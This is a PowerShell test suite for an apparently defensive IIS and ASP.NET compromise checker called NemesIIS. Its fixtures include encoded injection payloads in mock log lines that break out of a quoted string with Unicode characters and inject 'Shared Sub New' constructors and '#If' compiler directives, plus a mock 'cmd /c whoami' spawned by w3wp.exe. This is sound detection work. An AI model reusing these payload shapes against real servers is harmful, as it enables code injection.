# Portable regression checks; no live IIS, DISM, Security log or remoting access.
$ErrorActionPreference = 'Stop'
Set-StrictMode -Version 2.0
. (Join-Path $PSScriptRoot 'NemesIIS.Checks.ps1')

function Assert-True {
    param([bool]$Condition, [string]$Message)
    if (-not $Condition) { throw "FAILED: $Message" }
}
function Assert-Equal {
    param($Actual, $Expected, [string]$Message)
    if ($Actual -ne $Expected) { throw "FAILED: $Message (expected=$Expected, actual=$Actual)" }
}
function New-TestEvent {
    param([datetime]$Time, [string]$Data)
    $event = [pscustomobject]@{ TimeCreated = $Time; Id = 4688; Message = 'Mock process creation'; Xml = "<Event><EventData>$Data</EventData></Event>" }
    $event | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.Xml }
    $event
}

$temp = Join-Path ([IO.Path]::GetTempPath()) ('NemesIIS-tests-' + [guid]::NewGuid().ToString('N'))
[void](New-Item -ItemType Directory -Path $temp)
try {
    $aspRoot = Join-Path $temp 'aspnet-artifacts'
    [void](New-Item -ItemType Directory -Path $aspRoot)
    $separator = [string][char]0x2028
    $paragraph = [string][char]0x2029
    $quotes = @([string][char]0x201c, [string][char]0x201d, [string][char]0xff02, '&quot;')
    for ($i = 0; $i -lt $quotes.Count; $i++) {
        $record = '<preserve resultType="1" virtualPath="/test' + $quotes[$i] + ',1)' + $separator + 'private-marker"/>'
        [IO.File]::WriteAllText((Join-Path $aspRoot "record-$i.compiled"), $record)
    }
    $constructors = '<preserve resultType="1" virtualPath="/test' + $paragraph + 'Shared Sub New' + $separator + 'End Sub"/>'
    [IO.File]::WriteAllText((Join-Path $aspRoot 'constructor.compiled'), $constructors)
    [IO.File]::WriteAllText((Join-Path $aspRoot 'utf16.compiled'), $constructors, [Text.Encoding]::Unicode)
    [IO.File]::WriteAllText((Join-Path $aspRoot 'normal.compiled'), '<preserve resultType="1" virtualPath="/default.aspx"/>')
    [IO.File]::WriteAllText((Join-Path $aspRoot 'partial.compiled'), '<preserve resultType="1" virtualPath="/test' + $separator + 'Shared Sub New"/>')
    $dllPattern = [Text.Encoding]::Unicode.GetBytes('",12)' + $separator + 'private-marker')
    [IO.File]::WriteAllBytes((Join-Path $aspRoot 'App_Web_even.dll'), [byte[]](@(0x4d, 0x5a) + $dllPattern))
    [IO.File]::WriteAllBytes((Join-Path $aspRoot 'App_Web_odd.dll'), [byte[]](@(0x4d, 0x5a, 0xff) + $dllPattern))
    $dllConstructors = [Text.Encoding]::Unicode.GetBytes($separator + 'Shared Sub New' + $paragraph + 'End Sub')
    [IO.File]::WriteAllBytes((Join-Path $aspRoot 'App_Web_constructor.dll'), [byte[]](@(0x4d, 0x5a) + $dllConstructors))
    [IO.File]::WriteAllBytes((Join-Path $aspRoot 'App_Web_not_pe.dll'), [byte[]](@(0x00, 0x00) + $dllPattern))
    $large = [IO.File]::Create((Join-Path $aspRoot 'oversized.compiled'))
    try { $large.SetLength(64KB) } finally { $large.Dispose() }
    [IO.File]::WriteAllBytes((Join-Path $aspRoot 'invalid.compiled'), [byte[]]@(0xff, 0xff, 0xff))
    $artifacts = Read-NemesIISAspNetArtifacts -DefaultRoots @($aspRoot) -AdditionalRoots @($aspRoot) -Limit 2
    Assert-Equal $artifacts.Total 9 'Both build-record signatures and aligned or unaligned assembly signatures are detected'
    Assert-Equal $artifacts.Details.Count 2 'Artifact rows are capped without reducing the total'
    Assert-Equal $artifacts.Skipped 2 'Oversized and unreadable artifacts are surfaced as incomplete coverage'
    Assert-True (($artifacts.Issues -join ' ') -match 'size limit') 'Oversized artifact path is reported'
    Assert-True (($artifacts.Issues -join ' ') -match 'invalid.compiled') 'Invalid text encoding is reported'
    $allArtifacts = Read-NemesIISAspNetArtifacts -DefaultRoots @($aspRoot) -AdditionalRoots @() -Limit 50
    Assert-Equal @($allArtifacts.Details | Where-Object Artifact -eq 'Build record').Count 6 'Curly, fullwidth, encoded quotes, UTF-16 records and constructor markers match'
    Assert-Equal @($allArtifacts.Details | Where-Object Artifact -eq 'Compiled assembly').Count 3 'PE assemblies match at either UTF-16 alignment and on constructor markers'
    Assert-True (-not ((ConvertTo-Json -InputObject $allArtifacts.Details -Depth 4).Contains('private-marker'))) 'Evidence does not export payload contents'
    $missingRoot = Read-NemesIISAspNetArtifacts -DefaultRoots @() -AdditionalRoots @((Join-Path $temp 'missing-aspnet')) -Limit 5
    Assert-True ($missingRoot.Roots -eq 0 -and $missingRoot.Issues.Count -eq 1) 'Missing custom root is explicitly reported'
    $boundaryRoot = Join-Path $temp 'aspnet-boundaries'
    [void](New-Item -ItemType Directory -Path $boundaryRoot)
    $nearLimit = Join-Path $boundaryRoot 'near-limit.compiled'
    [IO.File]::WriteAllText($nearLimit, $constructors)
    $file = [IO.File]::OpenWrite($nearLimit)
    try { $file.SetLength(64KB - 1) } finally { $file.Dispose() }
    foreach ($case in @(@{ Name = 'at-limit.compiled'; Size = 64KB }, @{ Name = 'App_Web_at-limit.dll'; Size = 20MB })) {
        $file = [IO.File]::Create((Join-Path $boundaryRoot $case.Name))
        try { $file.SetLength($case.Size) } finally { $file.Dispose() }
    }
    $boundary = Read-NemesIISAspNetArtifacts -DefaultRoots @($boundaryRoot) -AdditionalRoots @() -Limit 5
    Assert-True ($boundary.Total -eq 1 -and $boundary.Skipped -eq 2) 'Exact record and assembly size limits are enforced without skipping a valid smaller record'
    $deniedDirectory = Join-Path $aspRoot 'restricted'
    [void](New-Item -ItemType Directory -Path $deniedDirectory)
    $realArtifactScan = ${function:Read-NemesIISAspNetArtifacts}
    & {
        function Get-ChildItem {
            param($LiteralPath, [switch]$Force, $ErrorAction)
            if ($LiteralPath -eq $deniedDirectory) { throw 'Mock directory access denied' }
            Microsoft.PowerShell.Management\Get-ChildItem -LiteralPath $LiteralPath -Force:$Force -ErrorAction $ErrorAction
        }
        $partial = & $realArtifactScan -DefaultRoots @($aspRoot) -AdditionalRoots @() -Limit 50
        Assert-True ($partial.Total -eq 9 -and ($partial.Issues -join ' ') -match 'access denied') 'Unreadable subdirectory does not discard other findings'
    }
    $emptyAspRoot = Join-Path $temp 'empty-aspnet'
    [void](New-Item -ItemType Directory -Path $emptyAspRoot)
    Write-Output 'PASS: ASP.NET build-record and assembly indicators, encodings, limits and coverage'

    $log = Join-Path $temp 'fixture.log'
    @'
#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status sc-substatus sc-win32-status
2026-12-10 10:00:00 127.0.0.1 GET /ExternalSource - 500 0 5
2026-12-10 10:01:00 127.0.0.1 GET /ExternalSource - 500 0 5
2026-12-10 10:02:00 127.0.0.1 GET /ok - 200 0 0
#Fields: sc-status cs-uri-stem cs-method sc-win32-status
403 /denied POST 0
500 /other POST 2
bad row
#Fields: date cs-method cs-uri-stem
2026-12-10 GET /no-status
'@ | Set-Content -LiteralPath $log
    $a = Read-NemesIISLogs -Files @(Get-Item -LiteralPath $log) -Limit 1
    Assert-Equal $a.IndicatorCount 2 'All indicator hits counted despite evidence limit'
    Assert-Equal $a.Indicators.Count 1 'Indicator evidence capped'
    Assert-Equal $a.Error500Count 3 'Changed W3C field order honored'
    Assert-Equal ($a.StatusSummary | Where-Object Status -eq '500').Count 3 'Status summary counts actual sc-status'
    Assert-Equal $a.Groups500.Count 2 '500 groups include all rows'
    Assert-Equal ($a.Groups500 | Where-Object Method -eq 'GET').Count 2 'Repeated 500 requests grouped'
    Assert-Equal $a.ParseIssues 2 'Malformed and missing-status rows reported'
    Assert-Equal $a.Errors500[0].LineNumber 2 'Evidence preserves source line'
    Write-Output 'PASS: W3C parsing, complete counts, grouping and truncation'

    $noHeader = Join-Path $temp 'no-header.log'
    '2026-12-10 GET /ok 200' | Set-Content -LiteralPath $noHeader
    $b = Read-NemesIISLogs -Files @(Get-Item -LiteralPath $noHeader)
    Assert-Equal $b.ParseIssues 1 'Missing W3C header reported'
    Assert-Equal $b.StatusSummary.Count 0 'Missing header not treated as parsed success'

    $shapeLog = Join-Path $temp 'request-shapes.log'
    @'
#Fields: cs-method cs-uri-stem cs-uri-query sc-status
GET /app/(X(A))/protected - 200
GET /WebResource.axd id=123 200
GET /normal path=%2e%2e 404
GET /normal - 200
#Fields: cs-method cs-uri-stem sc-status
GET /missing-query 200
'@ | Set-Content -LiteralPath $shapeLog
    $shapes = Read-NemesIISLogs -Files @(Get-Item -LiteralPath $shapeLog) -Limit 1
    Assert-Equal $shapes.RequestShapeCount 3 'IIS request shapes are matched in the parsed stem and query'
    Assert-Equal $shapes.RequestShapes.Count 1 'Request shape evidence is capped without reducing counts'
    Assert-Equal $shapes.RequestShapeMissingFields 1 'Missing W3C URI query fields are reported'
    Assert-Equal $shapes.RequestShapeRows 5 'Parsed request rows are counted even when URI fields are absent'

    $breakoutLog = Join-Path $temp 'nemesiis-breakout.log'
    $literalQuote = [string][char]0x201c
    $literalSeparator = [string][char]0x2029
    $breakoutLines = @(
        '#Fields: cs-method cs-uri-stem cs-uri-query sc-status',
        'GET /page%E2%80%9D%E2%80%A8 - 200',
        'GET /page%ef%bc%82 value=%e2%80%a9 500',
        'GET /page%25E2%2580%259C%25E2%2580%25A8 - 404',
        ('GET /page' + $literalQuote + $literalSeparator + ' - 200'),
        'GET /page%22%E2%80%A8 - 200',
        'GET /only%E2%80%9D - 200',
        'GET /only%E2%80%A8 - 200',
        'GET /invalid%XX - 200',
        'GET /normal - 200',
        '#Fields: cs-method cs-uri-stem cs-uri-query sc-status cs(User-Agent)',
        'GET /normal - 200 %22%E2%80%A8',
        '#Fields: cs-method cs-uri-stem sc-status',
        'GET /missing-query 200',
        'bad row',
        '#Fields: cs-method cs-uri-stem cs-uri-query sc-status',
        ('GET /' + ('a' * 32769) + ' - 200')
    )
    [IO.File]::WriteAllLines($breakoutLog, [string[]]$breakoutLines, (New-Object Text.UTF8Encoding($true)))
    $breakouts = Read-NemesIISLogs -Files @(Get-Item -LiteralPath $breakoutLog) -Limit 2
    Assert-Equal $breakouts.NemesIISRequestCount 5 'Breakout leads include encoded, double-encoded, split and literal characters, but not unrelated fields'
    Assert-Equal $breakouts.NemesIISRequests.Count 2 'Breakout evidence is capped while all matches are counted'
    Assert-Equal $breakouts.NemesIISRequests[0].LineNumber 2 'Breakout evidence retains the original log location'
    Assert-True ($breakouts.NemesIISRequests[0].Line -match '%E2%80%9D') 'Breakout evidence retains the original encoded request'
    Assert-Equal $breakouts.RequestShapeMissingFields 1 'Incomplete URI fields are reported for breakout analysis'
    Assert-Equal $breakouts.NemesIISRequestSkipped 1 'Oversized URIs are reported rather than passed to the decoder'
    Remove-Item -LiteralPath $breakoutLog

    $script:events = @(
        (New-TestEvent ([datetime]'2026-12-10') '<Data Name="TokenElevationType"/><Data Name="CommandLine">cmd /c whoami</Data><Data Name="NewProcessName">C:\Windows\cmd.exe</Data><Data Name="ParentProcessName">C:\Windows\System32\inetsrv\w3wp.exe</Data>'),
        (New-TestEvent ([datetime]'2026-11-10') '<Data Name="NewProcessName">C:\Windows\cmd.exe</Data><Data Name="CreatorProcessName">C:\Windows\System32\inetsrv\w3wp.exe</Data>'),
        (New-TestEvent ([datetime]'2026-11-02') '<Data Name="NewProcessName">C:\Windows\notepad.exe</Data>')
    )
    $eventRow = ConvertFrom-NemesIISEvent $script:events[0]
    Assert-Equal $eventRow.CommandLine 'cmd /c whoami' 'XML fields used rather than positional property indexes'
    Assert-True ((ConvertFrom-NemesIISEvent $script:events[1]).ParentProcess -match 'w3wp.exe$') 'CreatorProcessName fallback'
    Assert-True ($null -eq (ConvertFrom-NemesIISEvent $script:events[2]).ParentProcess) 'Missing parent retained as unavailable evidence'
    $emptyFields = New-TestEvent ([datetime]'2026-12-10') '<Data Name="CommandLine"></Data><Data Name="ParentProcessName"/><Data Name="CreatorProcessName">C:\Windows\System32\inetsrv\w3wp.exe</Data><Data Name="NewProcessName">C:\Windows\cmd.exe</Data>'
    $emptyFields.Xml = $emptyFields.Xml.Replace('<Event>', '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">')
    $emptyRow = ConvertFrom-NemesIISEvent $emptyFields
    Assert-Equal $emptyRow.CommandLine '' 'Empty command line remains visibly unavailable'
    Assert-True ($emptyRow.ParentProcess -match 'w3wp.exe$') 'Empty parent uses creator fallback with default event namespace'
    Assert-Equal $emptyRow.NewProcess 'C:\Windows\cmd.exe' 'Other fields survive empty named XML elements'
    foreach ($invalidData in @('', '<Data>value without a name</Data>')) {
        $errorMessage = ''
        try { [void](ConvertFrom-NemesIISEvent (New-TestEvent ([datetime]'2026-12-10') $invalidData)) }
        catch { $errorMessage = $_.Exception.Message }
        Assert-True ($errorMessage -match 'process event contains') 'Malformed event data is reported rather than silently ignored'
    }
    Write-Output 'PASS: Named XML event fields and missing evidence'

    $realCmgInventory = ${function:Get-NemesIISCMGInventory}
    & {
        function Get-CimInstance {
            param($Namespace, $ClassName, $ErrorAction)
            Assert-Equal $Namespace 'root\sms' 'CMG discovery uses the local SMS provider locator'
            Assert-Equal $ClassName 'SMS_ProviderLocation' 'CMG discovery uses the documented provider class'
            if ($script:cmgProviderMode -eq 'Missing') { return }
            [pscustomobject]@{ ProviderForLocalSite = $true; SiteCode = 'ABC'; Machine = 'site.example.test' }
        }
        function Get-Module { param($Name) [pscustomobject]@{ Name = $Name } }
        function Get-Location { [pscustomobject]@{ Path = $script:cmgLocation } }
        function Get-PSDrive {
            param($Name, $ErrorAction)
            if ($script:cmgExistingDrive) { [pscustomobject]@{ Provider = [pscustomobject]@{ Name = 'CMSite' }; Root = 'existing.example.test' } }
        }
        function New-PSDrive {
            param($Name, $PSProvider, $Root, $Scope, $ErrorAction)
            $script:cmgCreated = $true
            [pscustomobject]@{ Provider = [pscustomobject]@{ Name = $PSProvider }; Root = $Root }
        }
        function Set-Location { param($LiteralPath, $ErrorAction) $script:cmgLocation = $LiteralPath }
        function Remove-PSDrive { param($Name, $Scope, $ErrorAction) $script:cmgRemoved = $true }
        function Get-CMCloudManagementGateway {
            param($ErrorAction)
            Assert-Equal $script:cmgLocation 'ABC:' 'CMG cmdlet runs from the selected site drive'
            if ($script:cmgQueryMode -eq 'Denied') { throw 'Mock Configuration Manager access denied' }
            if ($script:cmgQueryMode -eq 'Empty') { return }
            [pscustomobject]@{ Name = 'cmg-one'; Fqdn = 'cmg.example.test'; ServiceCName = 'cmg.example.test'; AzureServiceID = 5 }
            [pscustomobject]@{ Name = 'cmg-two'; AzureServiceID = 6 }
        }
        $script:cmgProviderMode = ''; $script:cmgQueryMode = ''; $script:cmgExistingDrive = $false
        $script:cmgLocation = '/original'; $script:cmgCreated = $false; $script:cmgRemoved = $false
        $cmg = & $realCmgInventory
        Assert-Equal $cmg.Gateways.Count 2 'CMG inventory preserves multiple gateways'
        Assert-Equal $cmg.Gateways[0].Fqdn 'cmg.example.test' 'CMG identity is collected'
        Assert-Equal $cmg.Gateways[1].AzureServiceID '6' 'CMG identifiers are scalar report values'
        Assert-True ($script:cmgCreated -and $script:cmgRemoved -and $script:cmgLocation -eq '/original') 'Temporary site drive and location are restored'
        $script:cmgExistingDrive = $true; $script:cmgRemoved = $false; $script:cmgQueryMode = 'Empty'
        $cmg = & $realCmgInventory
        Assert-True ($cmg.Gateways.Count -eq 0 -and $cmg.Provider -eq 'existing.example.test' -and -not $script:cmgRemoved) 'An existing site drive is reused and never removed'
        $script:cmgExistingDrive = $false; $script:cmgQueryMode = 'Denied'; $script:cmgRemoved = $false
        $errorMessage = ''
        try { [void](& $realCmgInventory) } catch { $errorMessage = $_.Exception.Message }
        Assert-True ($errorMessage -match 'access denied' -and $script:cmgRemoved -and $script:cmgLocation -eq '/original') 'Query failure is propagated and the temporary drive is removed'
        $script:cmgProviderMode = 'Missing'; $errorMessage = ''
        try { [void](& $realCmgInventory) } catch { $errorMessage = $_.Exception.Message }
        Assert-True ($errorMessage -match 'site provider location') 'Missing local provider is not interpreted as no CMG'
    }
    Write-Output 'PASS: Documented CMG query, site-drive lifecycle and access failure'

    $realUpdateScan = ${function:Get-NemesIISWindowsUpdateScan}
    & {
        $update = [pscustomobject]@{
            KBArticleIDs = @('5137287'); Title = '.NET security update'; IsHidden = $true
            Identity = [pscustomobject]@{ UpdateID = 'mock-update-id' }
        }
        $searchResult = [pscustomobject]@{ ResultCode = 2; Updates = @($update) }
        $searcher = [pscustomobject]@{
            IncludePotentiallySupersededUpdates = $true; ServerSelection = 1
            Result = $searchResult; Criteria = ''
        }
        $searcher | Add-Member -MemberType ScriptMethod -Name Search -Value {
            param($criteria) $this.Criteria = $criteria; $this.Result
        }
        $session = [pscustomobject]@{ Searcher = $searcher }
        $session | Add-Member -MemberType ScriptMethod -Name CreateUpdateSearcher -Value { $this.Searcher }
        function New-Object {
            param($ComObject, $ErrorAction)
            if ($ComObject -ne 'Microsoft.Update.Session') { throw 'Unexpected COM object' }
            $session
        }
        $scan = & $realUpdateScan
        Assert-True ($searcher.Criteria -match 'IsHidden=0.*IsHidden=1') 'Windows Update scan includes both visible and hidden updates'
        Assert-True (-not $searcher.IncludePotentiallySupersededUpdates) 'Windows Update scan avoids potentially superseded updates'
        Assert-Equal $scan.Updates.Count 1 'Windows Update scan collects applicable results'
        Assert-Equal $scan.Updates[0].KbIds[0] '5137287' 'Windows Update scan retains KB identifier'
        Assert-True $scan.Updates[0].Hidden 'Windows Update scan retains hidden state'
        Assert-True ($scan.Source -match 'ServerSelection=1') 'Windows Update source selection is recorded'
        $searchResult.ResultCode = 3
        $errorMessage = ''
        try { [void](& $realUpdateScan) } catch { $errorMessage = $_.Exception.Message }
        Assert-True ($errorMessage -match 'result code 3') 'Partial Windows Update scan is an explicit failure'
    }
    Write-Output 'PASS: Windows Update query, hidden updates, result details and partial failure handling'

    function Get-HotFix {
        if ($script:hotfixMode -eq 'Error') { throw 'Mock hotfix inventory failure' }
        if ($script:hotfixMode -eq 'Empty') { return }
        if ($script:hotfixMode -eq 'IIS') {
            [pscustomobject]@{ HotFixID = 'KB5143584'; Description = 'Security Update'; InstalledOn = [datetime]'2026-12-11' }
            return
        }
        if ($script:hotfixMode -eq 'Offering') {
            [pscustomobject]@{ HotFixID = 'KB5139776'; Description = 'Offering'; InstalledOn = [datetime]'2026-12-12' }
            return
        }
        if ($script:hotfixMode -eq 'Undated') {
            [pscustomobject]@{ HotFixID = 'KB5137287'; Description = 'Security Update'; InstalledOn = $null }
            return
        }
        if ($script:hotfixMode -eq 'MixedDates') {
            [pscustomobject]@{ HotFixID = 'KB5137284'; Description = 'Security Update'; InstalledOn = $null }
        }
        [pscustomobject]@{ HotFixID = 'KB5137287'; Description = 'Security Update'; InstalledOn = [datetime]'2026-12-12' }
        [pscustomobject]@{ HotFixID = 'KB-old'; Description = 'Update'; InstalledOn = [datetime]'2026-11-01' }
    }
    function Get-CimInstance {
        param($ClassName, $ErrorAction)
        $script:cimCalls++
        if ($script:bootMode -eq 'Error') { throw 'Mock CIM access denied' }
        [pscustomobject]@{
            BuildNumber = $script:osBuild; ProductType = $script:productType; LastBootUpTime = $script:lastBoot
        }
    }
    function Get-NemesIISWindowsUpdateScan {
        $script:scanCalls++
        if ($script:scanMode -eq 'Error') { throw 'Mock WSUS unavailable' }
        $updates = @()
        if ($script:scanMode -eq 'Missing') {
            $updates = @([pscustomobject]@{
                KbIds = @('5137287'); Title = '.NET update'; Hidden = $true; UpdateId = 'test-update-id'
            })
        }
        if ($script:scanMode -eq 'Unrelated') {
            $updates = @([pscustomobject]@{
                KbIds = @('1234567'); Title = 'Unrelated update'; Hidden = $false; UpdateId = 'unrelated-id'
            })
        }
        if ($script:scanMode -eq 'IISMissing') {
            $updates = @([pscustomobject]@{
                KbIds = @('5143584'); Title = 'IIS security update'; Hidden = $false; UpdateId = 'iis-id'
            })
        }
        [pscustomobject]@{ Source = 'Mock configured WSUS'; Updates = $updates }
    }
    function Get-WindowsPackage {
        param([switch]$Online)
        [pscustomobject]@{ PackageName = 'NetFx-test'; PackageState = 'Installed' }
    }
    function Get-NemesIISDefaultAspNetRoots {
        if ($script:aspDefaultFailure) { throw 'Mock default root discovery failure' }
        $emptyAspRoot
    }
    function Get-NemesIISCMGInventory {
        if ($script:cmgMode -eq 'Denied') { throw 'Mock provider access denied' }
        $gateways = @()
        if ($script:cmgMode -eq 'Found') {
            $gateways = @(
                [pscustomobject]@{ SiteCode = 'ABC'; Provider = 'site.example.test'; Name = 'cmg-one'; Fqdn = 'cmg.example.test'; ServiceCName = ''; AzureServiceID = '5' },
                [pscustomobject]@{ SiteCode = 'ABC'; Provider = 'site.example.test'; Name = 'cmg-two'; Fqdn = ''; ServiceCName = ''; AzureServiceID = '6' }
            )
        }
        if ($script:cmgMode -eq 'NoIdentity') {
            $gateways = @([pscustomobject]@{ SiteCode = 'ABC'; Provider = 'site.example.test'; Name = ''; Fqdn = ''; ServiceCName = ''; AzureServiceID = '' })
        }
        [pscustomobject]@{ SiteCode = 'ABC'; Provider = 'site.example.test'; Gateways = $gateways }
    }
    function Import-Module { param($Name, $ErrorAction) }
    function Get-Website { [pscustomobject]@{ Name = 'SCCM'; State = 'Started'; PhysicalPath = $temp } }
    function Get-WebVirtualDirectory { [pscustomobject]@{ Site = 'SCCM'; Application = '/'; Path = '/dp'; PhysicalPath = $temp } }
    function Get-WebApplication { [pscustomobject]@{ Path = '/app'; PhysicalPath = $temp } }
    function Get-ScheduledTask {
        param($TaskPath, $ErrorAction)
        if ($script:taskMode -eq 'Error') { throw 'Mock task access denied' }
        if ($TaskPath -ne '\*') { throw 'Expected all task paths' }
        if ($script:taskMode -eq 'Found') {
            [pscustomobject]@{
                TaskPath = '\custom\'; TaskName = 'WinDefUpdBoot'; State = 'Ready'
                Principal = [pscustomobject]@{ UserId = 'SYSTEM' }
                Actions = @([pscustomobject]@{ Execute = 'powershell.exe'; Arguments = '-File test.ps1' })
            }
        }
    }
    function Get-MpPreference {
        param($ErrorAction)
        if ($script:defenderMode -eq 'Error') { throw 'Mock Defender unavailable' }
        [pscustomobject]@{
            ExclusionPath = @('C:\example'); ExclusionProcess = @(); ExclusionExtension = @()
        }
    }
    function Get-WinEvent {
        param($FilterHashtable, [switch]$Oldest, [int]$MaxEvents, $ErrorAction)
        if ($script:eventFailure -eq 'Denied') { throw 'Security log access denied (mock)' }
        if ($FilterHashtable.Id -ne 4688) {
            $script:eventQueries += ,$FilterHashtable
            if ($script:failedEventId -eq $FilterHashtable.Id) { throw "Event $($FilterHashtable.Id) access denied (mock)" }
            if ($script:historicalEmptyMode) {
                $record = New-Object Management.Automation.ErrorRecord (
                    (New-Object InvalidOperationException 'No events found'), 'NoMatchingEventsFound',
                    [Management.Automation.ErrorCategory]::ObjectNotFound, $null)
                throw $record
            }
            $script:historicalEvents | Where-Object { $_.Id -eq $FilterHashtable.Id -and $_.TimeCreated -ge $FilterHashtable.StartTime }
            return
        }
        if ($script:eventFailure -eq 'Empty') {
            $record = New-Object Management.Automation.ErrorRecord (
                (New-Object InvalidOperationException 'No events found'), 'NoMatchingEventsFound',
                [Management.Automation.ErrorCategory]::ObjectNotFound, $null)
            throw $record
        }
        if ($Oldest) { $script:events | Sort-Object TimeCreated | Select-Object -First 1 }
        else { $script:events | Where-Object TimeCreated -ge $FilterHashtable.StartTime }
    }
    $script:eventFailure = ''; $script:hotfixMode = ''; $script:scanMode = ''; $script:scanCalls = 0
    $script:historicalEvents = @(); $script:eventQueries = @(); $script:failedEventId = 0; $script:historicalEmptyMode = $false
    $script:taskMode = ''; $script:defenderMode = ''; $script:cmgMode = ''; $script:aspDefaultFailure = $false
    $script:bootMode = ''; $script:osBuild = '20348'; $script:productType = 3
    $script:lastBoot = [datetime]'2026-12-13T08:00:00'; $script:cimCalls = 0
    $webFile = Join-Path $temp 'test.aspx'
    'Mock fixture, not a web shell' | Set-Content -LiteralPath $webFile
    (Get-Item -LiteralPath $webFile).LastWriteTime = [datetime]'2026-12-10'
    $options = @{
        CheckIds = @($script:NemesIISCheckNames.Keys); DetailLimit = 1; Role = 'Distribution point'
        LogPath = $temp; AdditionalPaths = @($temp)
        PatchSince = [datetime]'2026-12-08'; FileSince = [datetime]'2026-11-01'
        EventSince = [datetime]'2026-11-01'; FollowUpSince = [datetime]'2026-12-09'
    }
    $results = @(Invoke-NemesIISChecks $options)
    Assert-Equal $results.Count 29 'All checks, including likely attack requests, are represented'
    Assert-Equal $script:scanCalls 1 'Both update assessments share one Windows Update scan'
    Assert-Equal @($results | Where-Object Status -eq 'Error').Count 0 'All checks execute with mocked server APIs'
    $updates = $results | Where-Object CheckId -eq 'Updates'
    Assert-Equal $updates.Total 1 'Patch date filters inventory'
    Assert-Equal $updates.Status 'Review' 'Hotfix presence is not reported as a security pass'
    Assert-Equal ($results | Where-Object CheckId -eq 'StatusSummary').Status 'Warning' 'Parse gaps affect status analysis'
    $iis = $results | Where-Object CheckId -eq 'IISProcesses'
    Assert-Equal $iis.Total 2 'IIS parents detected across schema variants'
    Assert-Equal $iis.Status 'Warning' 'Missing process evidence exposed'
    Assert-True $iis.Truncated 'Process evidence truncation exposed'
    Assert-Equal ($results | Where-Object CheckId -eq 'PostPatchProcesses').Total 1 'Follow-up event date applied'
    Assert-Equal ($results | Where-Object CheckId -eq 'Retention').Status 'Warning' 'Retention gap exposed'
    Assert-Equal ($results | Where-Object CheckId -eq 'WebFiles').Total 1 'Overlapping IIS roots do not duplicate file evidence'
    Assert-Equal ($results | Where-Object CheckId -eq 'PatchAssessment').Status 'Warning' 'Empty update scan never claims protection'
    $shapeCheck = $results | Where-Object CheckId -eq 'IISRequestShapes'
    Assert-True ($shapeCheck.Status -eq 'Warning' -and $shapeCheck.Total -eq 3) 'Request-shape check retains matches and warns about incomplete URI fields'
    Write-Output 'PASS: All 29 checks, shared update scan, date windows and incomplete evidence'

    $attackRoot = Join-Path $temp 'attack-check'
    [void](New-Item -ItemType Directory -Path $attackRoot)
    $attackLog = Join-Path $attackRoot 'attack.log'
    $attackLines = @(
        '#Fields: cs-method cs-uri-stem cs-uri-query sc-status cs(User-Agent)',
        'GET /%23If+P=0+End+Sub+Shared+Sub+New+End+Sub+%23Const+P=1/Windows/WinSxS/aspnet_webadmin/default.aspx - 404 test',
        'GET /existing.aspx code=%2553hared%2BSub%2BNew%2BEnd%2BSub%2B%2523If 500 test',
        'GET /Shared+Sub+New+End+Sub/WinSxS/aspnet_webadmin/default.aspx - 200 test',
        'GET /WinSxS/aspnet_webadmin/default.aspx - 200 test',
        'GET /Shared+Sub+New+End+Sub - 200 test',
        'GET /normal - 200 Shared+Sub+New+End+Sub+%23If',
        '#Fields: cs-method cs-uri-stem sc-status',
        'GET /missing-query 200',
        '#Fields: cs-method cs-uri-stem cs-uri-query sc-status',
        ('GET /' + ('a' * 32769) + ' - 200'),
        'bad row'
    )
    [IO.File]::WriteAllLines($attackLog, [string[]]$attackLines)
    $attackOptions = $options.Clone()
    $attackOptions.LogPath = $attackRoot; $attackOptions.CheckIds = @('NemesIISAttackRequests')
    $attackResult = @(Invoke-NemesIISChecks $attackOptions)[0]
    Assert-True ($attackResult.Status -eq 'Action required' -and $attackResult.Total -eq 3 -and $attackResult.Truncated) 'Attack patterns trigger red even when coverage is incomplete and details are capped'
    Assert-True ($attackResult.Details[0].Line -match '404' -and $attackResult.Details[0].Indicator -match 'constructor and compiler directive') 'Honeypot-shaped 404 retains the original request and reason'
    Assert-True ($attackResult.Summary -match 'missing URI fields=1' -and $attackResult.Summary -match 'characters=1' -and $attackResult.Summary -match 'do not prove execution') 'High-priority result retains coverage gaps and avoids a compromise verdict'
    $attackView = ConvertTo-NemesIISViewResult -Result $attackResult -Target 'example-server'
    Assert-True $attackView.InvestigationLead 'Likely attack requests surface incident guidance'
    $alert = Get-NemesIISAttackAlert -Results @($attackView)
    Assert-True ($alert -match 'example-server' -and $alert -match 'do not prove code execution' -and $alert -match 'authorized testing') 'End-of-run alert identifies affected targets without claiming compromise'
    Assert-True ($alert.Contains([string]$attackView.Details[0].Path)) 'Attack alert includes the retained log path for the affected target'
    $otherAttack = $attackView.PSObject.Copy()
    $otherAttack.Target = 'other.example.test'
    $otherAttack.Details = @(
        [pscustomobject]@{ Path = 'C:\inetpub\logs\W3SVC1\first.log'; Line = 'private payload' },
        [pscustomobject]@{ Path = 'C:\inetpub\logs\W3SVC1\first.log' },
        [pscustomobject]@{ Path = 'C:\inetpub\logs\W3SVC2\second.log' },
        [pscustomobject]@{ Path = 'C:\inetpub\logs\W3SVC3\third.log' }
    )
    $multiAlert = Get-NemesIISAttackAlert -Results @($attackView, $otherAttack)
    Assert-True ($multiAlert -match '(?s)Target: other\.example\.test.*first\.log.*second\.log' -and $multiAlert -notmatch 'third\.log|private payload') 'Alert associates capped, unique log paths with the correct target without copying payloads'
    Assert-True ($multiAlert -match 'first 50 retained evidence rows' -and $multiAlert -match 'other logs may be omitted') 'Alert explains sampled and potentially incomplete paths'
    $otherAttack.Details = @(
        @(1..50 | ForEach-Object { [pscustomobject]@{ Path = 'C:\logs\repeated.log' } })
        [pscustomobject]@{ Path = 'C:\logs\after-sample.log' }
    )
    $sampledAlert = Get-NemesIISAttackAlert -Results @($otherAttack)
    Assert-True ($sampledAlert -match 'repeated\.log' -and $sampledAlert -notmatch 'after-sample\.log') 'Alert samples no more than 50 retained rows per target'
    $manyAttacks = @(1..6 | ForEach-Object {
        $copy = $attackView.PSObject.Copy()
        $copy.Target = "host$_.example.test"
        $copy
    })
    $manyAlert = Get-NemesIISAttackAlert -Results $manyAttacks
    Assert-True ($manyAlert -match '6 target\(s\)' -and $manyAlert -match 'host5\.example\.test' -and $manyAlert -notmatch 'host6\.example\.test' -and $manyAlert -match 'Additional targets') 'Alert bounds the target list and reports omitted targets'
    $otherAttack.Details = @()
